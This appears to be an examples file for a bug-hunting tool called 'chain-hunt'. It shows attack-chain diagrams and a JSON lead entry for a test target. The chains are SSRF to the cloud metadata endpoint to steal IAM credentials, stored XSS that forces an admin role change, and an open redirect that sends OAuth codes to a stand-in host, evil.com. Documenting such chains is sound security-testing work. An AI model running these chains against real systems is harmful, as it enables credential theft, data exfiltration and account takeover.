# chain-hunt — Examples

Confirmed findings on `app.target.com`: SSRF in `/api/fetch` (url param), stored XSS
in admin ticket view, open redirect in `/login?next=`.

```markdown
# chains.md

## Chain 1 — SSRF → metadata → internal (critical)
[SSRF /api/fetch?url=] --GET 169.254.169.254/latest/meta-data/iam/--> [IAM role creds]
  --AWS SDK signed req--> [internal S3 bucket listing] ==PII dump==
proof: metadata role name returned via SSRF (redacted creds); chain prereq = confirmed SSRF lead

## Chain 2 — stored XSS (admin) → ATO (critical)
[XSS in ticket view] --admin opens ticket--> [JS auto-POST /admin/users/role as admin]
  ==attacker account becomes admin==
proof: role-change request fired from admin session (screenshot), prereq = confirmed stored-xss lead

## Chain 3 — open redirect → OAuth code theft (high)
[open redirect /login?next=] --redirect_uri=https://app.t.com/cb?next=//evil.com--> [code on evil.com]
  --no PKCE--> [token exchange] ==ATO==
```

Lead entry:

```json
{ "chain": ["ssrf-hunt:L3"], "path": "SSRF→IMDS→IAM creds→internal S3",
  "end_impact": "cloud data access", "proof": "last link only: signed request with leaked role (redacted)",
  "severity_hint": "critical" }
```

Log to `chain-leads.json` + `notes/session-<date>.md`.
